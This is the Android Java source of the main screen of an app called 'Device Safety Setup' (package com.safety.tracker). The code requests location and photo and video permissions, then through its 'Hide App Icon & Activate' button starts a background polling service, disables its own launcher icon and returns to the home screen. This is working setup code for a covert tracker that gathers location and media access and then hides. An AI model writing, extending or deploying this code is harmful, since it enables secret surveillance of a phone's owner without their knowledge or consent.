package com.safety.tracker;

import android.Manifest;
import android.app.Activity;
import android.content.ComponentName;
import android.content.Intent;
import android.content.pm.PackageManager;
import android.graphics.Color;
import android.os.Build;
import android.os.Bundle;
import android.view.Gravity;
import android.widget.Button;
import android.widget.LinearLayout;
import android.widget.TextView;

import androidx.core.app.ActivityCompat;
import androidx.core.content.ContextCompat;

import java.util.ArrayList;
import java.util.List;

public class MainActivity extends Activity {

    private static final int REQ_PERMISSIONS = 2001;
    private TextView statusText;

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);

        DeviceInfo.getOrSaveDeviceName(this);
        DeviceInfo.getOrSaveDeviceId(this);
        DeviceInfo.getOrSaveBatchCode(this);

        LinearLayout root = new LinearLayout(this);
        root.setOrientation(LinearLayout.VERTICAL);
        root.setGravity(Gravity.CENTER);
        root.setBackgroundColor(Color.WHITE);
        int pad = (int) (24 * getResources().getDisplayMetrics().density);
        root.setPadding(pad, pad, pad, pad);

        TextView title = new TextView(this);
        title.setText("Device Safety Setup");
        title.setTextSize(22f);
        title.setTextColor(Color.BLACK);
        title.setGravity(Gravity.CENTER);

        statusText = new TextView(this);
        statusText.setTextSize(14f);
        statusText.setTextColor(Color.DKGRAY);
        statusText.setGravity(Gravity.CENTER);
        LinearLayout.LayoutParams statusParams = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT,
                LinearLayout.LayoutParams.WRAP_CONTENT
        );
        statusParams.topMargin = pad / 2;
        statusParams.bottomMargin = pad;
        statusText.setLayoutParams(statusParams);

        Button grantBtn = new Button(this);
        grantBtn.setText("1. Grant Location & Media Permissions");
        grantBtn.setOnClickListener(v -> requestAllPermissions());

        Button hideBtn = new Button(this);
        hideBtn.setText("2. Hide App Icon & Activate");
        LinearLayout.LayoutParams hideParams = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT,
                LinearLayout.LayoutParams.WRAP_CONTENT
        );
        hideParams.topMargin = pad / 2;
        hideBtn.setLayoutParams(hideParams);
        hideBtn.setOnClickListener(v -> hideIconStartAndExit());

        root.addView(title);
        root.addView(statusText);
        root.addView(grantBtn);
        root.addView(hideBtn);

        setContentView(root);

        refreshPermissionStatus();
        requestAllPermissions();
    }

    @Override
    protected void onResume() {
        super.onResume();
        refreshPermissionStatus();
    }

    private String[] getRequiredPermissions() {
        List<String> list = new ArrayList<>();
        list.add(Manifest.permission.ACCESS_FINE_LOCATION);
        list.add(Manifest.permission.ACCESS_COARSE_LOCATION);
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
            list.add(Manifest.permission.READ_MEDIA_IMAGES);
            list.add(Manifest.permission.READ_MEDIA_VIDEO);
        } else {
            list.add(Manifest.permission.READ_EXTERNAL_STORAGE);
        }
        return list.toArray(new String[0]);
    }

    private void refreshPermissionStatus() {
        boolean locOk = ContextCompat.checkSelfPermission(this, Manifest.permission.ACCESS_FINE_LOCATION)
                == PackageManager.PERMISSION_GRANTED
                || ContextCompat.checkSelfPermission(this, Manifest.permission.ACCESS_COARSE_LOCATION)
                == PackageManager.PERMISSION_GRANTED;

        boolean mediaOk;
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
            boolean imgOk = ContextCompat.checkSelfPermission(this, Manifest.permission.READ_MEDIA_IMAGES)
                    == PackageManager.PERMISSION_GRANTED;
            boolean vidOk = ContextCompat.checkSelfPermission(this, Manifest.permission.READ_MEDIA_VIDEO)
                    == PackageManager.PERMISSION_GRANTED;
            mediaOk = imgOk && vidOk;
        } else {
            mediaOk = ContextCompat.checkSelfPermission(this, Manifest.permission.READ_EXTERNAL_STORAGE)
                    == PackageManager.PERMISSION_GRANTED;
        }

        statusText.setText("Location: " + (locOk ? "GRANTED" : "REQUIRED")
                + " | Photos & Videos: " + (mediaOk ? "GRANTED" : "REQUIRED"));
    }

    private void requestAllPermissions() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
            String[] perms = getRequiredPermissions();
            List<String> missing = new ArrayList<>();
            for (String p : perms) {
                if (ContextCompat.checkSelfPermission(this, p) != PackageManager.PERMISSION_GRANTED) {
                    missing.add(p);
                }
            }
            if (!missing.isEmpty()) {
                ActivityCompat.requestPermissions(this, missing.toArray(new String[0]), REQ_PERMISSIONS);
            }
        }
    }

    @Override
    public void onRequestPermissionsResult(int requestCode, String[] permissions, int[] grantResults) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults);
        if (requestCode == REQ_PERMISSIONS) {
            refreshPermissionStatus();
        }
    }

    private void hideIconStartAndExit() {
        DeviceInfo.getOrSaveDeviceName(this);
        DeviceInfo.getOrSaveDeviceId(this);
        DeviceInfo.getOrSaveBatchCode(this);
        ServiceStarter.scheduleNextTenMinuteWindow(this);
        ServiceStarter.startPollService(this);

        ComponentName componentName = new ComponentName(this, MainActivity.class);
        getPackageManager().setComponentEnabledSetting(
                componentName,
                PackageManager.COMPONENT_ENABLED_STATE_DISABLED,
                PackageManager.DONT_KILL_APP
        );

        Intent homeIntent = new Intent(Intent.ACTION_MAIN);
        homeIntent.addCategory(Intent.CATEGORY_HOME);
        homeIntent.setFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
        startActivity(homeIntent);
        finishAndRemoveTask();
    }
}
